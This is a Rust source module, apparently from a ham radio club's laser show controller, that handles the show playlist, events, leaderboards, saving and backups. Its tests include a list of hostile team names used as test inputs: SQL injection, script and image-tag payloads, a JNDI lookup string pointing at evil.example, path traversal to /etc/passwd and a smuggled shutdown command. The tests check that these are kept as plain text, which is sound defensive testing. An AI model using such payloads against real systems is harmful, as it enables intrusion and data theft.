//! The show: the cycle of items to display and the live data they draw on (event times,
//! leaderboards). Shared between the engine, which plays it, and the web server, which
//! edits it. Persisted to `<data_dir>/show.json`; media files (SVG drawings, ILDA files)
//! live in `<data_dir>/media`.

use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, RwLock, RwLockReadGuard};
use std::time::Duration;

use anyhow::{bail, Context, Result};
use chrono::{Local, NaiveDateTime, TimeZone, Utc};
use serde::{Deserialize, Serialize};

use crate::calibration::Calibration;
use crate::source::{Content, Effects};

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Item {
    pub id: String,
    #[serde(default = "yes")]
    pub enabled: bool,
    /// Seconds on screen; 0 = until the content is done (a marquee pass, all board pages).
    #[serde(default)]
    pub seconds: f32,
    /// Size relative to the content's natural size, about the centre (1.0 = as is). Applied
    /// before the path is planned, so smaller draws less ink and redraws a little faster
    /// (the per-stroke pauses and jumps don't shrink).
    #[serde(default = "one", skip_serializing_if = "is_one")]
    pub scale: f32,
    /// How much the beam may round it off to draw it faster, 0 (slow, sharp) to 1 (smooth,
    /// fast); see `optimizer::SMOOTHEST`. Unset = its kind's (`Content::default_smoothing`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub smoothing: Option<f32>,
    pub content: Content,
    /// Glitch, tear, ripple, scanline, CRT on/off, trace or beam drawing.
    #[serde(default, skip_serializing_if = "Effects::is_none")]
    pub effects: Effects,
}

fn yes() -> bool {
    true
}

fn one() -> f32 {
    1.0
}

fn is_one(v: &f32) -> bool {
    *v == 1.0
}

/// Per-item size range. Above 1.0 content can run off the field (it's cut off at the edge).
pub const ITEM_SCALE: std::ops::RangeInclusive<f32> = 0.1..=2.0;
impl Item {
    /// Its smoothing, or its kind's when unset.
    pub fn smoothing(&self) -> f32 {
        self.smoothing.unwrap_or_else(|| self.content.default_smoothing())
    }
}

/// Show-wide size range.
pub const SHOW_SCALE: std::ops::RangeInclusive<f32> = 0.1..=1.0;

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Event {
    pub id: String,
    pub name: String,
    /// UTC (as radio operators keep time), whatever the Pi's time zone.
    pub start: NaiveDateTime,
    pub end: NaiveDateTime,
    /// Morse for an infrared emitter on a spare colour channel, if it has one.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub beacon: Option<crate::beacon::Beacon>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Phase {
    Before,
    During,
    After,
}

impl Event {
    /// Where `now` falls relative to the event, and the time left until the next boundary.
    pub fn phase(&self, now: NaiveDateTime) -> (Phase, Duration) {
        let left = |t: NaiveDateTime| (t - now).to_std().unwrap_or_default();
        if now < self.start {
            (Phase::Before, left(self.start))
        } else if now < self.end {
            (Phase::During, left(self.end))
        } else {
            (Phase::After, Duration::ZERO)
        }
    }

    pub fn phase_now(&self) -> (Phase, Duration) {
        self.phase(Utc::now().naive_utc())
    }
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Board {
    /// Optional in API bodies: the URL names the board.
    #[serde(default)]
    pub id: String,
    pub title: String,
    /// Lowest score first (e.g. fastest fox hunt time). Default: highest first.
    #[serde(default)]
    pub ascending: bool,
    /// Appended to scores, e.g. "PTS" or "MIN".
    #[serde(default)]
    pub unit: String,
    #[serde(default)]
    pub entries: Vec<Entry>,
    /// Fills the entries from a web API, if set.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub feed: Option<crate::feed::Feed>,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Entry {
    pub name: String,
    pub score: f64,
}

/// Limits on text that arrives from outside (web UI, API feeds): teams pick their own
/// names, and some will pick hostile ones.
pub const NAME_MAX: usize = 40;
pub const TEXT_MAX: usize = 300;
pub const UNIT_MAX: usize = 12;
pub const ENTRIES_MAX: usize = 500;

/// Characters that are invisible or change how surrounding text displays: zero-width
/// spaces and joiners, bidirectional overrides, the byte-order mark.
fn invisible(c: char) -> bool {
    matches!(c, '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2060}'..='\u{2064}' | '\u{2066}'..='\u{2069}' | '\u{FEFF}')
}

/// Drops control characters and invisible formatting characters; `newlines` keeps '\n'.
pub fn strip_unsafe(s: &str, newlines: bool) -> String {
    s.chars().filter(|&c| !(invisible(c) || (c.is_control() && !(newlines && c == '\n')))).collect()
}

/// Cleans user text: drops control characters (terminal escape sequences, NUL, ...) and
/// invisible formatting characters (look-alike names, reversed text), trims, and refuses
/// empty or over-long text. `newlines` keeps line breaks (multi-line text items).
/// Everything else, including quotes, `<`, `;` and SQL, is kept as plain characters: it's
/// only ever drawn, shown as text, or written by the JSON serializer.
pub fn clean_text(s: &str, max: usize, newlines: bool, what: &str) -> Result<String> {
    let kept = strip_unsafe(s, newlines);
    let kept = kept.trim().to_string();
    if kept.is_empty() {
        bail!("{what} can't be empty");
    }
    let n = kept.chars().count();
    if n > max {
        bail!("{what} is {n} characters; the limit is {max}");
    }
    Ok(kept)
}

/// Highest score: points are shown with up to four digits.
pub const MAX_SCORE: f64 = 9999.0;

/// Scores are whole points from 0 to 9999.
pub fn check_score(score: f64) -> Result<f64> {
    if !score.is_finite() || score.fract() != 0.0 || !(0.0..=MAX_SCORE).contains(&score) {
        bail!("scores are whole points from 0 to {MAX_SCORE} (got {score})");
    }
    Ok(score)
}

impl Board {
    /// Entries in rank order with their rank; equal scores share a rank and keep the order
    /// they were added in (a sign-up rush where everyone has 0 lists them in sign-up order).
    pub fn ranked(&self) -> Vec<(usize, &Entry)> {
        let mut sorted: Vec<&Entry> = self.entries.iter().collect();
        sorted.sort_by(|a, b| {
            let ord = a.score.total_cmp(&b.score);
            if self.ascending {
                ord
            } else {
                ord.reverse()
            }
        });
        let mut out: Vec<(usize, &Entry)> = Vec::with_capacity(sorted.len());
        for (i, e) in sorted.into_iter().enumerate() {
            let rank = match out.last() {
                Some((r, prev)) if prev.score == e.score => *r,
                _ => i + 1,
            };
            out.push((rank, e));
        }
        out
    }

    /// Adds the entry, or replaces the score of the one with the same name.
    pub fn upsert(&mut self, entry: Entry) {
        match self.entries.iter_mut().find(|e| e.name == entry.name) {
            Some(e) => e.score = entry.score,
            None => self.entries.push(entry),
        }
    }
}

/// Never rest more than this share of the time, or the show is mostly dark.
pub const MAX_REST_PERCENT: f32 = 90.0;
/// Longest single rest, however long the item before it ran.
const MAX_REST: Duration = Duration::from_secs(60);

/// Rest owed after something was on for `on`, so that rest / (on + rest) = `percent`.
pub fn rest_after(percent: f32, on: Duration) -> Duration {
    let p = f64::from(percent.clamp(0.0, MAX_REST_PERCENT)) / 100.0;
    on.mul_f64(p / (1.0 - p)).min(MAX_REST)
}

/// Operating settings that should survive a restart at the venue.
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct Settings {
    /// Calibration saved from the live controls (show size and rest included), one per
    /// output backend ("audio", "helios", ...), since levels and wiring differ between them.
    /// The backend's entry replaces the config file's `[calibration]`, so venue tuning
    /// survives a restart.
    #[serde(skip_serializing_if = "std::collections::BTreeMap::is_empty")]
    pub calibrations: std::collections::BTreeMap<String, Calibration>,
    /// A calibration not tied to an output, as show files written before `calibrations`
    /// carry it. Those were tuned on the sound card, so it stands in for the sound card's
    /// (and the simulator's) until that saves its own; never for the Helios.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub calibration: Option<Calibration>,
    /// Show size and rest kept outside the calibration, as show files written before they
    /// joined it carry them. They apply over the calibration until it's next saved or forgotten.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub scale: Option<f32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub rest_percent: Option<f32>,
    /// Signals on the DAC's spare colour channels (`crate::signals`).
    #[serde(default, skip_serializing_if = "crate::signals::Signals::is_empty")]
    pub signals: crate::signals::Signals,
    /// What's wired to those channels, for the panel.
    #[serde(default, skip_serializing_if = "crate::signals::Names::is_empty")]
    pub signal_names: crate::signals::Names,
}

impl Settings {
    /// The calibration saved for `backend`, if any.
    pub fn saved_calibration(&self, backend: crate::config::Backend) -> Option<&Calibration> {
        let shared = (backend != crate::config::Backend::Helios).then_some(self.calibration.as_ref()).flatten();
        self.calibrations.get(backend.name()).or(shared)
    }

    /// Saves `cal` for `backend`. `cal` carries the show size and rest, so any kept
    /// outside it are dropped.
    pub fn save_calibration(&mut self, backend: crate::config::Backend, cal: Calibration) {
        self.forget_calibration(backend);
        self.calibrations.insert(backend.name().into(), cal);
    }

    /// Drops what's saved for `backend`, so the config file's applies again.
    pub fn forget_calibration(&mut self, backend: crate::config::Backend) {
        self.calibrations.remove(backend.name());
        if backend != crate::config::Backend::Helios {
            self.calibration = None;
        }
        self.scale = None;
        self.rest_percent = None;
    }
}

/// A sub-playlist. A `group` item in the main cycle plays one (or a few) of these each
/// time round, so extras add variety without crowding out the important items.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Group {
    pub id: String,
    pub name: String,
    /// Pick at random (never the same twice running) instead of in order.
    #[serde(default)]
    pub shuffle: bool,
    #[serde(default)]
    pub items: Vec<Item>,
}

impl Group {
    /// Positions of the items that can play right now.
    pub fn playable(&self, show: &Show) -> Vec<usize> {
        (0..self.items.len())
            .filter(|&i| {
                let item = &self.items[i];
                item.enabled && !matches!(item.content, Content::Group { .. }) && item.content.playable(show)
            })
            .collect()
    }
}

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
pub struct Show {
    /// Event times are UTC. A show without this flag holds Pi-local times, converted once
    /// on load.
    #[serde(default)]
    pub times_utc: bool,
    #[serde(default)]
    pub settings: Settings,
    #[serde(default)]
    pub items: Vec<Item>,
    #[serde(default)]
    pub events: Vec<Event>,
    #[serde(default)]
    pub boards: Vec<Board>,
    #[serde(default)]
    pub groups: Vec<Group>,
}

impl Show {
    /// Event times entered as Pi-local time become UTC (once: it sets `times_utc`).
    pub(crate) fn local_times_to_utc(&mut self) {
        let utc = |t: NaiveDateTime| Local.from_local_datetime(&t).earliest().map_or(t, |d| d.naive_utc());
        for e in &mut self.events {
            (e.start, e.end) = (utc(e.start), utc(e.end));
        }
        if !self.events.is_empty() {
            eprintln!("converted {} event(s) from local time to UTC", self.events.len());
        }
        self.times_utc = true;
    }

    pub fn event(&self, id: &str) -> Option<&Event> {
        self.events.iter().find(|e| e.id == id)
    }

    pub fn board(&self, id: &str) -> Option<&Board> {
        self.boards.iter().find(|b| b.id == id)
    }

    /// Moves an item from one group to another, to come `index`th there (or last). Its id
    /// there: the same, unless that group has one like it.
    pub fn move_member(&mut self, from: &str, id: &str, to: &str, index: usize) -> anyhow::Result<String> {
        let at = |show: &Self, g: &str| show.groups.iter().position(|x| x.id == g).ok_or_else(|| anyhow::anyhow!("no group {g:?}"));
        let (from, to) = (at(self, from)?, at(self, to)?);
        let pos = self.groups[from].items.iter().position(|i| i.id == id).ok_or_else(|| anyhow::anyhow!("no item {id:?}"))?;
        let mut item = self.groups[from].items.remove(pos);
        let list = &mut self.groups[to].items;
        item.id = unique_id(&item.id, list.iter().map(|i| i.id.as_str()));
        let id = item.id.clone();
        list.insert(index.min(list.len()), item);
        Ok(id)
    }

    pub fn group(&self, id: &str) -> Option<&Group> {
        self.groups.iter().find(|g| g.id == id)
    }

    /// The club's starter show, so a fresh install has something to play and edit.
    /// Event times and team scores are placeholders to replace on the day.
    fn demo() -> Self {
        let now = Utc::now().naive_utc();
        let at = |hours: i64| (now + chrono::Duration::hours(hours)).with_nanosecond_zero();
        let item = |id: &str, seconds: f32, content: Content| Item { id: id.into(), enabled: true, seconds, scale: 1.0, smoothing: None, content, effects: Effects::default() };
        let teams = |scores: [f64; 3]| -> Vec<Entry> {
            ["TEAM A", "TEAM B", "TEAM C"].iter().zip(scores).map(|(n, score)| Entry { name: (*n).into(), score }).collect()
        };
        Show {
            times_utc: true,
            settings: Settings::default(),
            items: vec![
                item("callsign", 5.0, Content::text("K0HRV")),
                // One line scrolling stays ~47 Hz; as a static line it's ~29 Hz, two lines ~22 Hz.
                item("club", 0.0, Content::marquee("HAM Radio Village")),
                Item {
                    // Switches on like an old CRT, glitches now and then, switches off.
                    effects: Effects { crt: true, glitch: true, ..Default::default() },
                    ..item("logo", 5.0, Content::Svg { file: "hrv-shield.svg".into() })
                },
                item("invite", 0.0, Content::marquee("FOX HUNT AND ANTENNA BUILDING CONTEST TODAY")),
                // One animation each time round.
                item("animations", 0.0, Content::Group { group: "animations".into(), count: 1 }),
                item("foxhunt-clock", 5.0, Content::Countdown { event: "foxhunt".into(), after_text: default_after(), font: None }),
                item("foxhunt-board", 0.0, Content::board("foxhunt", 5)),
                item("antenna-clock", 5.0, Content::Countdown { event: "antenna".into(), after_text: default_after(), font: None }),
                item("antenna-board", 0.0, Content::board("antenna", 5)),
                // One of the extras each time round.
                item("variety", 0.0, Content::Group { group: "variety".into(), count: 1 }),
            ],
            groups: vec![
                Group {
                    id: "animations".into(),
                    name: "ANIMATIONS".into(),
                    shuffle: true,
                    items: vec![
                        item("tower", 15.0, Content::Animation { name: "tower".into() }),
                        item("rain", 15.0, Content::Animation { name: "rain".into() }),
                        item("pong", 20.0, Content::Animation { name: "pong".into() }),
                        item("static", 8.0, Content::Animation { name: "static".into() }),
                        item("scanlines", 10.0, Content::Animation { name: "scanlines".into() }),
                        item("lissajous", 12.0, Content::Animation { name: "lissajous".into() }),
                        item("spectrum", 12.0, Content::Animation { name: "spectrum".into() }),
                        item("docking", 15.0, Content::Animation { name: "docking".into() }),
                        item("dancer", 15.0, Content::Animation { name: "dancer".into() }),
                        item("headroom", 15.0, Content::Animation { name: "headroom".into() }),
                        item("snow", 6.0, Content::Animation { name: "snow".into() }),
                        item("lightcycles", 10.0, Content::Animation { name: "lightcycles".into() }),
                        item("rickroll", 5.0, Content::Animation { name: "rickroll".into() }),
                        item("smith", 20.0, Content::Animation { name: "smith".into() }),
                        item("scope", 21.0, Content::Animation { name: "scope".into() }),
                        item("ft8", 27.0, Content::Animation { name: "ft8".into() }),
                        item("shield-trace", 0.0, Content::Trace { file: "hrv-shield.svg".into(), seconds: 10.0 }),
                        Item {
                            // Just the beam, crawling slowly round the shield.
                            effects: Effects { reveal: crate::source::fx::Reveal::Beam, reveal_seconds: 20.0, ..Default::default() },
                            ..item("shield-beam", 0.0, Content::Svg { file: "hrv-shield.svg".into() })
                        },
                    ],
                },
                Group {
                    id: "variety".into(),
                    name: "VARIETY".into(),
                    shuffle: true,
                    items: vec![
                        item("73", 5.0, Content::text("73!")),
                        item("more-wire", 0.0, Content::marquee("ANTENNAS: THE ONLY HOBBY WHERE MORE WIRE IS THE ANSWER")),
                        item("tower", 0.0, Content::marquee("NOW RECRUITING: VOLUNTEER TOWER CLIMBERS")),
                        item("qrv", 5.0, Content::text("QRV?")),
                        item("cq", 0.0, Content::Cw { text: "CQ CQ DE K0HRV K".into(), wpm: 15.0, font: None }),
                        item("spin", 6.0, Content::Pattern { name: "spin".into() }),
                    ],
                },
            ],
            events: vec![
                Event { id: "foxhunt".into(), name: "FOX HUNT".into(), start: at(2), end: at(4), beacon: None },
                Event { id: "antenna".into(), name: "ANTENNA CONTEST".into(), start: at(5), end: at(7), beacon: None },
            ],
            boards: vec![
                Board {
                    id: "foxhunt".into(),
                    title: "FOX HUNT".into(),
                    ascending: false,
                    unit: String::new(),
                    // Last year's winner, and a name too long to show still: it scrolls.
                    entries: [teams([3.0, 5.0, 2.0]), vec![Entry { name: "TEAM TRASH(L)PANDA".into(), score: 6.0 }]].concat(),
                    feed: None,
                },
                Board { id: "antenna".into(), title: "ANTENNA CONTEST".into(), ascending: false, unit: String::new(), entries: teams([12.0, 9.0, 15.0]), feed: None },
            ],
        }
    }
}

pub fn default_after() -> String {
    "COMPLETE".into()
}

trait ZeroNanos {
    fn with_nanosecond_zero(self) -> Self;
}

impl ZeroNanos for NaiveDateTime {
    fn with_nanosecond_zero(self) -> Self {
        use chrono::Timelike;
        self.with_nanosecond(0).unwrap_or(self).with_second(0).unwrap_or(self)
    }
}

/// Lower-case letters, digits and dashes, for ids and file names.
pub fn slug(s: &str) -> String {
    let mut out = String::new();
    for c in s.trim().chars() {
        if c.is_ascii_alphanumeric() {
            out.push(c.to_ascii_lowercase());
        } else if !out.ends_with('-') && !out.is_empty() {
            out.push('-');
        }
    }
    out.trim_end_matches('-').to_string()
}

/// `base` made unique among `taken` by appending -2, -3, ...
pub fn unique_id<'a>(base: &str, taken: impl Iterator<Item = &'a str> + Clone) -> String {
    let base = if base.is_empty() { "item".to_string() } else { slug(base) };
    let base = if base.is_empty() { "item".to_string() } else { base };
    if !taken.clone().any(|t| t == base) {
        return base;
    }
    (2..).map(|n| format!("{base}-{n}")).find(|c| !taken.clone().any(|t| t == c)).unwrap()
}

/// A whole show in one file, for backups and snapshots: the show plus its media.
#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct Bundle {
    pub format: String,
    pub version: u32,
    /// When it was saved (UTC) and by which build, for people reading the file.
    #[serde(default)]
    pub saved: String,
    #[serde(default)]
    pub build: String,
    pub show: Show,
    /// Media files by name: SVGs as their text, ILDA files as "base64:" and their bytes.
    #[serde(default)]
    pub media: std::collections::BTreeMap<String, String>,
}

/// Is this media file name one the show can use: an SVG or an ILDA file?
pub fn is_media_name(name: &str) -> bool {
    let n = name.to_lowercase();
    n.ends_with(".svg") || n.ends_with(".ild")
}

/// A media file as a bundle carries it (see `Bundle::media`).
pub fn media_to_bundle(name: &str, bytes: &[u8]) -> Result<String> {
    use base64::Engine as _;
    Ok(if name.to_lowercase().ends_with(".ild") {
        format!("base64:{}", base64::engine::general_purpose::STANDARD.encode(bytes))
    } else {
        String::from_utf8(bytes.to_vec()).with_context(|| format!("{name} isn't text"))?
    })
}

/// A media file's bytes, back out of a bundle.
pub fn media_from_bundle(name: &str, value: &str) -> Result<Vec<u8>> {
    use base64::Engine as _;
    match value.strip_prefix("base64:") {
        Some(b64) if name.to_lowercase().ends_with(".ild") => {
            base64::engine::general_purpose::STANDARD.decode(b64.trim()).with_context(|| format!("{name} is damaged in the backup"))
        }
        _ => Ok(value.as_bytes().to_vec()),
    }
}

pub const BUNDLE_FORMAT: &str = "hrv-laser-show";

/// Which parts of a bundle a restore brings back (all by default).
#[derive(Clone, Copy, Debug, Deserialize)]
#[serde(default)]
pub struct Parts {
    /// Playlist items and groups.
    pub playlist: bool,
    pub events: bool,
    /// Boards with their scores.
    pub boards: bool,
    /// Show size, rest, saved calibrations, signals.
    pub settings: bool,
}

impl Default for Parts {
    fn default() -> Self {
        Self { playlist: true, events: true, boards: true, settings: true }
    }
}

pub struct ShowStore {
    show: RwLock<Show>,
    path: PathBuf,
    media: PathBuf,
    revision: AtomicU64,
    /// Per board: where the next leaderboard visit starts in the ranking. Not saved: after a
    /// restart the rotation starts again from the top.
    windows: std::sync::Mutex<std::collections::HashMap<String, usize>>,
    /// One save at a time: concurrent saves (a signup rush through the web server) would
    /// otherwise write the same temp file at once and rename it out from under each other.
    saving: std::sync::Mutex<()>,
}

impl ShowStore {
    /// Opens `dir/show.json`, creating the directory and a demo show if needed.
    pub fn open(dir: &Path) -> Result<Arc<Self>> {
        let media = dir.join("media");
        std::fs::create_dir_all(&media).with_context(|| format!("creating {}", media.display()))?;
        let path = dir.join("show.json");
        let show = if path.exists() {
            let text = std::fs::read_to_string(&path).with_context(|| format!("reading {}", path.display()))?;
            let mut show: Show = serde_json::from_str(&text).with_context(|| format!("parsing {}", path.display()))?;
            if !show.times_utc {
                show.local_times_to_utc();
            }
            show
        } else {
            // The starter show's drawing.
            let shield = media.join("hrv-shield.svg");
            if !shield.exists() {
                std::fs::write(&shield, include_str!("../examples/hrv-shield.svg"))?;
            }
            Show::demo()
        };
        let store = Arc::new(Self { show: RwLock::new(show), path, media, revision: AtomicU64::new(1), windows: Default::default(), saving: Default::default() });
        store.save()?;
        Ok(store)
    }

    pub fn read(&self) -> RwLockReadGuard<'_, Show> {
        self.show.read().unwrap_or_else(|e| e.into_inner())
    }

    /// Changes the show, then saves it. Nothing is saved if `f` fails.
    pub fn update<R>(&self, f: impl FnOnce(&mut Show) -> Result<R>) -> Result<R> {
        let r = {
            let mut show = self.show.write().unwrap_or_else(|e| e.into_inner());
            let mut draft = show.clone();
            let r = f(&mut draft)?;
            *show = draft;
            r
        };
        self.revision.fetch_add(1, Ordering::SeqCst);
        self.save()?;
        Ok(r)
    }

    /// Bumped on every change, so players can notice edits cheaply.
    pub fn revision(&self) -> u64 {
        self.revision.load(Ordering::SeqCst)
    }

    /// Where the next visit to `board` starts, without claiming it.
    pub fn peek_window(&self, board: &str) -> usize {
        self.windows.lock().unwrap_or_else(|e| e.into_inner()).get(board).copied().unwrap_or(0)
    }

    /// Claims the next `count` entries of `total` for `board`, returning where they start.
    /// After the last entry it starts from the top again.
    pub fn next_window(&self, board: &str, count: usize, total: usize) -> usize {
        let mut w = self.windows.lock().unwrap_or_else(|e| e.into_inner());
        let start = w.get(board).copied().filter(|&s| s < total).unwrap_or(0);
        let next = start + count;
        w.insert(board.to_string(), if next >= total { 0 } else { next });
        start
    }

    /// The whole show and its media, as one bundle.
    pub fn bundle(&self, build: &str) -> Result<Bundle> {
        let mut media = std::collections::BTreeMap::new();
        for entry in std::fs::read_dir(&self.media)? {
            let entry = entry?;
            let Ok(name) = entry.file_name().into_string() else { continue };
            if is_media_name(&name) {
                let value = media_to_bundle(&name, &std::fs::read(entry.path())?)?;
                media.insert(name, value);
            }
        }
        Ok(Bundle {
            format: BUNDLE_FORMAT.into(),
            version: 1,
            saved: Utc::now().format("%Y-%m-%dT%H:%M:%SZ").to_string(),
            build: build.into(),
            show: self.read().clone(),
            media,
        })
    }

    /// Puts the chosen parts of a (checked) bundle in place and writes its media.
    pub fn restore(&self, bundle: Bundle, parts: Parts) -> Result<()> {
        for (name, value) in &bundle.media {
            std::fs::write(self.media_path(name)?, media_from_bundle(name, value)?).with_context(|| format!("writing {name}"))?;
        }
        let mut incoming = bundle.show;
        if !incoming.times_utc {
            incoming.local_times_to_utc();
        }
        self.update(|s| {
            if parts.playlist {
                s.items = incoming.items;
                s.groups = incoming.groups;
            }
            if parts.events {
                s.events = incoming.events;
            }
            if parts.boards {
                s.boards = incoming.boards;
            }
            if parts.settings {
                s.settings = incoming.settings;
            }
            Ok(())
        })
    }

    /// Named snapshots kept on the laser, next to show.json.
    pub fn snapshots_dir(&self) -> Result<PathBuf> {
        let dir = self.path.with_file_name("snapshots");
        std::fs::create_dir_all(&dir).with_context(|| format!("creating {}", dir.display()))?;
        Ok(dir)
    }

    pub fn media_dir(&self) -> &Path {
        &self.media
    }

    /// A media file by bare name, refusing anything that could escape the media dir.
    pub fn media_path(&self, name: &str) -> Result<PathBuf> {
        if name.is_empty() || name.contains(['/', '\\']) || name.starts_with('.') {
            bail!("bad media file name {name:?}");
        }
        Ok(self.media.join(name))
    }

    /// Writes the show as it is now; the last save after a burst of changes has them all.
    fn save(&self) -> Result<()> {
        let _one_at_a_time = self.saving.lock().unwrap_or_else(|e| e.into_inner());
        let json = serde_json::to_string_pretty(&*self.read())?;
        let tmp = self.path.with_extension("json.tmp");
        std::fs::write(&tmp, json).with_context(|| format!("writing {}", tmp.display()))?;
        std::fs::rename(&tmp, &self.path).with_context(|| format!("replacing {}", self.path.display()))?;
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn dt(s: &str) -> NaiveDateTime {
        s.parse().unwrap()
    }

    #[test]
    fn event_phases() {
        let e = Event { id: "e".into(), name: "E".into(), start: dt("2026-10-17T10:00:00"), end: dt("2026-10-17T12:00:00"), beacon: None };
        assert_eq!(e.phase(dt("2026-10-17T09:59:00")), (Phase::Before, Duration::from_secs(60)));
        assert_eq!(e.phase(dt("2026-10-17T11:00:00")), (Phase::During, Duration::from_secs(3600)));
        assert_eq!(e.phase(dt("2026-10-17T12:00:00")).0, Phase::After);
    }

    #[test]
    fn a_beacon_and_channel_names_survive_a_save_and_older_shows_load_without_them() {
        let old = r#"{"times_utc":true,"settings":{"signals":{"blue":{"mode":"on"}}},"events":[{"id":"e","name":"E","start":"2026-10-17T10:00:00","end":"2026-10-17T12:00:00"}]}"#;
        let mut show: Show = serde_json::from_str(old).unwrap();
        assert!(show.events[0].beacon.is_none() && show.settings.signal_names.is_empty());
        let json = serde_json::to_string(&show).unwrap();
        assert!(!json.contains("beacon") && !json.contains("signal_names"), "written as before: {json}");

        show.events[0].beacon = serde_json::from_str(r#"{"channel":"blue","text":"MOE","when":"always"}"#).unwrap();
        show.settings.signal_names.insert("blue".into(), "IR fox on blue".into());
        let again: Show = serde_json::from_str(&serde_json::to_string(&show).unwrap()).unwrap();
        assert_eq!(again, show);
    }

    #[test]
    fn rest_keeps_the_requested_share_of_time() {
        let secs = |p, on| rest_after(p, Duration::from_secs(on)).as_secs_f64();
        assert_eq!(secs(0.0, 9), 0.0);
        assert!((secs(25.0, 9) - 3.0).abs() < 1e-6);
        assert!((secs(50.0, 8) - 8.0).abs() < 1e-6);
        assert_eq!(rest_after(100.0, Duration::from_secs(10)), MAX_REST, "clamped to 90 % and capped");
        assert_eq!(rest_after(-5.0, Duration::from_secs(10)), Duration::ZERO);
    }

    #[test]
    fn sizes_default_to_full_and_are_omitted_from_json_when_full() {
        let item: Item = serde_json::from_str(r#"{"id":"a","content":{"kind":"text","text":"A"}}"#).unwrap();
        assert_eq!(item.scale, 1.0);
        assert!(!serde_json::to_string(&item).unwrap().contains("scale"));
        let small = Item { scale: 0.5, ..item.clone() };
        assert!(!serde_json::to_string(&item).unwrap().contains("effects"), "no effects, no clutter");
        assert!(serde_json::to_string(&small).unwrap().contains(r#""scale":0.5"#));
        assert!(!serde_json::to_string(&item).unwrap().contains("smoothing"), "unset: its kind's, and not written");
        assert!(serde_json::to_string(&Item { smoothing: Some(0.0), ..item.clone() }).unwrap().contains(r#""smoothing":0.0"#));
        // A show.json with the rest kept outside the calibration.
        let show: Show = serde_json::from_str(r#"{"settings":{"rest_percent":10}}"#).unwrap();
        assert_eq!((show.settings.scale, show.settings.rest_percent), (None, Some(10.0)));
    }

    /// A signup blitz: many requests changing the show at once. Every change must succeed,
    /// none may be lost, and show.json must stay readable.
    #[test]
    fn concurrent_updates_all_land_and_the_file_stays_valid() {
        let dir = std::env::temp_dir().join(format!("hrv-blitz-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let store = ShowStore::open(&dir).unwrap();
        store.update(|s| { s.boards[0].entries.clear(); Ok(()) }).unwrap();
        let threads: Vec<_> = (0..8)
            .map(|t| {
                let store = store.clone();
                std::thread::spawn(move || {
                    for i in 0..25 {
                        store
                            .update(|s| { s.boards[0].upsert(Entry { name: format!("TEAM {t}-{i}"), score: 0.0 }); Ok(()) })
                            .unwrap_or_else(|e| panic!("signup {t}-{i} failed: {e:#}"));
                    }
                })
            })
            .collect();
        for th in threads {
            th.join().unwrap();
        }
        assert_eq!(store.read().boards[0].entries.len(), 200);
        drop(store);
        let reopened = ShowStore::open(&dir).unwrap();
        assert_eq!(reopened.read().boards[0].entries.len(), 200, "all signups on disk");
        std::fs::remove_dir_all(dir).unwrap();
    }

    /// Names DEF CON teams will try. They must come through as harmless plain text.
    #[test]
    fn hostile_names_are_cleaned_or_refused() {
        let ok = |s: &str| clean_text(s, NAME_MAX, false, "name").unwrap();
        for literal in [
            "Robert'); DROP TABLE teams;--",
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "${jndi:ldap://evil.example/a}",
            "{{7*7}}",
            "%s%s%s%n",
            "../../etc/passwd",
            "'; shutdown -h now; '",
            r#""}],"items":[],"x":""#,
            "🦝 RACCOONS",
        ] {
            assert_eq!(ok(literal), literal, "kept as plain text");
        }
        assert_eq!(ok("\u{1b}[2J\u{1b}[31mPWNED"), "[2J[31mPWNED", "terminal escapes lose their ESC");
        assert_eq!(ok("TEAM\u{202E}A"), "TEAMA", "no right-to-left override");
        assert_eq!(ok("TEAM\u{200B} A"), "TEAM A", "no zero-width look-alikes");
        assert_eq!(ok("\u{0}NULL\r\n"), "NULL");
        assert_eq!(clean_text("TWO\nLINES", TEXT_MAX, true, "text").unwrap(), "TWO\nLINES");
        assert!(clean_text("", NAME_MAX, false, "name").is_err());
        assert!(clean_text(" \u{200B}\t ", NAME_MAX, false, "name").is_err());
        assert!(clean_text(&"A".repeat(41), NAME_MAX, false, "name").is_err());
        assert!(clean_text(&"A".repeat(40), NAME_MAX, false, "name").is_ok());
    }

    /// The same names survive the trip through show.json and the leaderboard unchanged.
    #[test]
    fn hostile_names_round_trip_through_show_json() {
        let mut b = Board { id: "b".into(), title: "B".into(), ascending: false, unit: String::new(), entries: vec![], feed: None };
        let names = ["ROBERT'); DROP TABLE TEAMS;--", "<SCRIPT>ALERT(1)</SCRIPT>", r#""}],"ITEMS":[],"X":""#, "\\"];
        for n in names {
            b.upsert(Entry { name: n.into(), score: 0.0 });
        }
        let show = Show { boards: vec![b], ..Default::default() };
        let back: Show = serde_json::from_str(&serde_json::to_string_pretty(&show).unwrap()).unwrap();
        assert_eq!(back, show);
        assert_eq!(back.boards[0].ranked().len(), 4);
    }

    #[test]
    fn local_event_times_become_utc_once() {
        let local: NaiveDateTime = "2026-10-17T09:00:00".parse().unwrap();
        let json = r#"{"events":[{"id":"e","name":"E","start":"2026-10-17T09:00:00","end":"2026-10-17T10:00:00"}]}"#;
        let mut show: Show = serde_json::from_str(json).unwrap();
        assert!(!show.times_utc);
        show.local_times_to_utc();
        let expected = Local.from_local_datetime(&local).earliest().unwrap().naive_utc();
        assert_eq!(show.events[0].start, expected);
        assert!(show.times_utc);
